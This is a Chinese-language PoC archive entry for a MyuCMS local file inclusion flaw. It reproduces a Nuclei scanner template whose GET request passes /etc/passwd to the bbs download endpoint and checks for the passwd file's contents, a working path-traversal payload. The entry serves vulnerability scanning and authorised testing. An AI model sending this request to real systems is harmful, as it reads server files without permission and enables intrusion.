---
title: 'myucms-lfr: MyuCMS - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: MyuCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/myucms-lfr.yaml
biupoc_url: https://poc.biu.life/ti/Jw0-65jifA3lphkIodFqLbRFeAdp-iCljrWByCkjZqNJUhxz-_Amfb5z5vV_hMVo-hiiED3FwD4PRDlwMD9OBKo
references:
- https://s4e.io/tools/myucms-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/myucms-lfr.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.2.2
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/nuclei/vulnscan/high/myucms-lfr.yaml
---

# myucms-lfr: MyuCMS - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Jw0-65jifA3lphkIodFqLbRFeAdp-iCljrWByCkjZqNJUhxz-_Amfb5z5vV_hMVo-hiiED3FwD4PRDlwMD9OBKo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MyuCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

MyuCMS is vulnerable to local file inclusion.

## PoC

```yaml
id: myucms-lfr

info:
  name: MyuCMS - Local File Inclusion
  author: princechaddha
  severity: high
  description: MyuCMS is vulnerable to local file inclusion.
  reference:
    - https://blog.csdn.net/yalecaltech/article/details/104908257
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: myucms,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php/bbs/index/download?url=/etc/passwd&name=1.txt&local=1"

    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
# digest: 4a0a00473045022062c179fdcea241da8bb9dd9358f37305cc45f248e1672a0bff1637418ae20b9b02210081c3fbffbee118e2ec928d0746e4dbde1aa501eee946dc4053160dd10fa674cf:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_myucms-lfr-myucms-local-file-inclusion.yaml`](../../pocs/2025/2025_myucms-lfr-myucms-local-file-inclusion.yaml)


## 参考链接

- https://s4e.io/tools/myucms-local-file-inclusion
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/myucms-lfr.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.2.2
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/nuclei/vulnscan/high/myucms-lfr.yaml
